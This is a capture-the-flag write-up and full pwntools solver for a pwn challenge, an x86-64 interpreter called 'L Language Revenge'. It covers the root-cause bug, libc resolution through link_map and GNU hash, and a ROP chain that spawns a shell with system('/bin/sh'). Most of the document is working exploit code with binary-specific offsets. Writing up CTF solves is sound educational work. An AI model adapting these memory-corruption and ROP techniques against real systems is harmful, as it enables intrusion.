# BKISC CTF 2026 — L Language Revenge

## Summary

- Category: pwn (native x86-64 language interpreter)
- Status: exploit validated locally; no organizer flag recovered
- Binary Build ID: 49cfb4e3fbda7aeca400af6c28015dc55573aa7e
- Runtime used for validation: Ubuntu 24.04 with the supplied loader and libc
- Reuse: a public write-up informed the vulnerability mechanism and exploitation approach. This is an adapted solve for the supplied build, not an independent solve.
- Source: [L Language Revenge public write-up](https://github.com/nhh9905/CTF/blob/c50ef01c781374aad155aaeedb29019f0d8e2595/BKISC%20CTF%202026/pwn_l-language-revenge/WRITEUP.md)

The bundled local flag file contains only a placeholder. The solver demonstrated code execution and printed that placeholder; a real flag requires the organizer service or a genuine challenge flag file.

## Root cause

The interpreter mishandles an indexed string assignment when evaluating a target and index with side effects. It validates/resolves the left-hand side before evaluating the right-hand side, but the right-hand-side helper changes the global string being assigned. During the final store, the index/target state is evaluated again, leaving a stale Value pointer in play.

The payload uses this behavior to corrupt the string representation and expand its apparent length. It then uses controlled pointer and length changes for byte reads and writes. In the L payload, ix() returns index zero once and then returns the attacker-controlled o; rm() and am() mutate global strings while the assignment is in progress. The initial trigger is:

    o=-8; v=200; n=0; s[ix()]=rm();

The exact result is build-dependent. On this binary, GDB confirmed a string length of 200 and a backing data pointer suitable for the subsequent memory primitives.

## Exploit chain

1. Trigger the stale indexed-assignment behavior and establish byte-wise memory access through the string data pointer and length.
2. Leak the PIE base and the string data pointer from interpreter stack values. The solver has an alternate leak pair in case the first PIE candidate is not page-aligned.
3. Read the DT_DEBUG value from the PIE dynamic section, follow r_debug and the link_map list to the supplied libc, then resolve system and environ from libc's GNU hash and dynamic symbol tables. This avoids hardcoding libc symbol offsets.
4. Starting at environ, scan the stack for the interpreter return address at PIE + 248852. Replace that return slot with an alignment ret, pop rdi; ret, a pointer to /bin/sh, and system.
5. When the interpreter returns, the chain runs system("/bin/sh"). The runner sends a command to read the flag file.

For this supplied build, the payload uses these PIE-relative locations: DT_DEBUG's value at +1348848, the return-site search value at +248852, ret at +81946, and pop rdi; ret at +139678. These offsets are specific to this binary and should not be carried to another build.

The ELF includes PIE, Full RELRO, a stack canary, NX, and GNU properties for SHSTK/IBT. The local Ubuntu container accepted the ROP chain. The GNU property note alone does not establish that shadow-stack enforcement was active, so this validation should not be generalized to a runtime enforcing SHSTK.

## Environment note

Running with the host's unrelated system libraries failed because its libm required GLIBC_ABI_DT_X86_64_PLT, which the supplied libc does not provide. The Dockerfile's Ubuntu 24.04 runtime is the compatible validation environment. Install the pwntools dependency and run the solver from this directory:

    python3 -m pip install pwntools
    python3 solve.py

For an organizer-provided service, the script also accepts:

    python3 solve.py --remote HOST PORT

No remote endpoint was supplied during this solve.

## Validation

Ran the solver from the challenge directory:

    python3 solve.py

It exited with status 0 and printed:

    Send your program (end with __EOF__):
    flag{fake}

This confirms the local exploit reached a shell and read the bundled file. The returned text is a placeholder, not the competition flag.

## Complete solver

Install pwntools with python3 -m pip install pwntools. The complete solver below uses pwntools tubes for both the local Docker process and an optional remote service.

    #!/usr/bin/env python3
    """Exploit for BKISC CTF 2026 pwn: L Language Revenge."""
    
    import argparse
    import re
    import sys
    from pathlib import Path
    
    from pwn import context, log, process, remote
    
    PROGRAM = r'''
    string s="AAAAAAAA";
    string t="BBBBBBBB";
    string c="CCCCCCCC";
    int n=0;
    int o=0;
    int v=0;
    int b=0;
    int h=0;
    int d=0;
    int p=0;
    int z=0;
    int ix(){ if(n==0){ n=1; return 0; } return o; }
    int rm(){ s=t; c=t; return v; }
    int am(){ s=t; h=b; return v; }
    int ub(int x){ int y=c[x]; if(y<0){ return y+256; } return y; }
    int rr(int x){ return ub(x)+(ub(x+1)<<8)+(ub(x+2)<<16)+(ub(x+3)<<24)+(ub(x+4)<<32)+(ub(x+5)<<40)+(ub(x+6)<<48)+(ub(x+7)<<56); }
    int wb(int a,int x){ b=a; v=x; o=0; n=0; s[ix()]=am(); return 0; }
    int wq(int a,int x){ z=wb(a,x&255); z=wb(a+1,(x>>8)&255); z=wb(a+2,(x>>16)&255); z=wb(a+3,(x>>24)&255); z=wb(a+4,(x>>32)&255); z=wb(a+5,(x>>40)&255); z=wb(a+6,(x>>48)&255); z=wb(a+7,(x>>56)&255); return 0; }
    int pt(int a){ z=wq(d-16,a); z=wq(d-8,65535); return 0; }
    int rq(int a){ z=pt(a); return ub(0)+(ub(1)<<8)+(ub(2)<<16)+(ub(3)<<24)+(ub(4)<<32)+(ub(5)<<40)+(ub(6)<<48)+(ub(7)<<56); }
    int rd(int a){ z=pt(a); return ub(0)+(ub(1)<<8)+(ub(2)<<16)+(ub(3)<<24); }
    int dy(int a,int g){ int x=0; while(1){ x=rq(a); if(x==0){ return 0; } if(x==g){ return rq(a+8); } a=a+16; } return 0; }
    int ml(int a){ int i=0; while(i<120){ z=pt(a+i); if(c[0]==108 && c[1]==105 && c[2]==98 && c[3]==99 && c[4]==46 && c[5]==115 && c[6]==111 && c[7]==46 && c[8]==54){ return 1; } if(c[0]==0){ return 0; } i=i+1; } return 0; }
    int fl(int m){ while(m!=0){ if(ml(rq(m+8))==1){ return m; } m=rq(m+24); } return 0; }
    int mt(int a,int y){ z=pt(a); if(y==1){ if(c[0]==115 && c[1]==121 && c[2]==115 && c[3]==116 && c[4]==101 && c[5]==109 && c[6]==0){ return 1; } } if(y==2){ if(c[0]==101 && c[1]==110 && c[2]==118 && c[3]==105 && c[4]==114 && c[5]==111 && c[6]==110 && c[7]==0){ return 1; } } return 0; }
    int gs(int lb,int ld,int y){ int g=dy(ld,1879047925); int nb=rd(g); int so=rd(g+4); int bs=rd(g+8); int st=dy(ld,5); int sy=dy(ld,6); int hs=485418122; if(y==2){ hs=1805901222; } int bk=g+16+bs*8; int bi=hs-(hs/nb)*nb; int i=rd(bk+bi*4); if(i<so){ return 0; } int ch=bk+nb*4+(i-so)*4; int hv=0; int na=0; while(1){ hv=rd(ch); if((hv|1)==(hs|1)){ na=st+rd(sy+i*24); if(mt(na,y)==1){ return lb+rq(sy+i*24+8); } } if((hv&1)!=0){ return 0; } i=i+1; ch=ch+4; } return 0; }
    int sr(int e,int r){ int a=e-8; while(a>e-65536){ if(rq(a)==r){ return a; } a=a-8; } return 0; }
    int pwn(){ o=-8; v=200; n=0; s[ix()]=rm(); d=rr(144)-160; p=rr(88)-1011104; if(p-(p/4096)*4096!=0){ d=rr(120)-24; p=rr(184)-1011136; } int rg=rq(p+1348848); int lm=fl(rq(rg+8)); int lb=rq(lm); int ld=rq(lm+16); int sy=gs(lb,ld,1); int en=gs(lb,ld,2); int ev=rq(en); int ra=sr(ev,p+248852); z=wb(d,47); z=wb(d+1,98); z=wb(d+2,105); z=wb(d+3,110); z=wb(d+4,47); z=wb(d+5,115); z=wb(d+6,104); z=wb(d+7,0); z=wq(ra,p+81946); z=wq(ra+8,p+139678); z=wq(ra+16,d); z=wq(ra+24,sy); return 0; }
    pwn();
    __EOF__'''
    
    PROMPT = b"Send your program (end with __EOF__):"
    FLAG_RE = re.compile(rb"[A-Za-z0-9_-]+\{[^}\r\n]{1,200}\}")
    
    def run_tube(io):
        """Send the L program, then collect output from the spawned shell."""
        output = io.recvuntil(PROMPT, timeout=10)
        if PROMPT not in output:
            raise RuntimeError(f"target prompt not received: {output!r}")
    
        log.info("sending exploit program")
        io.sendline(PROGRAM.encode())
    
        # Give the interpreter time to execute the ROP chain while retaining any
        # output produced during that interval.
        output += io.recvrepeat(timeout=1.5)
        io.sendline(b"cat /home/ctf/flag.txt 2>/dev/null || cat flag.txt; exit")
        output += io.recvall(timeout=5)
        return output
    
    
    def exploit_remote(host, port):
        io = remote(host, int(port), timeout=10)
        try:
            return run_tube(io)
        finally:
            io.close()
    
    
    def exploit_local():
        root = Path(__file__).resolve().parent
        cmd = [
            "docker", "run", "--rm", "-i",
            "-v", f"{root}:/chal", "-w", "/chal",
            "ubuntu:24.04", "./chall_release",
        ]
        io = process(cmd, cwd=str(root))
        io.settimeout(10)
        try:
            return run_tube(io)
        finally:
            io.close()
    
    
    def main():
        parser = argparse.ArgumentParser(description=__doc__)
        parser.add_argument("--remote", nargs=2, metavar=("HOST", "PORT"))
        args = parser.parse_args()
    
        context.log_level = "info"
        output = exploit_remote(*args.remote) if args.remote else exploit_local()
        sys.stdout.buffer.write(output)
        if not FLAG_RE.search(output):
            raise SystemExit("no flag-like output; inspect the exploit output and target build")
    
    if __name__ == "__main__":
        main()


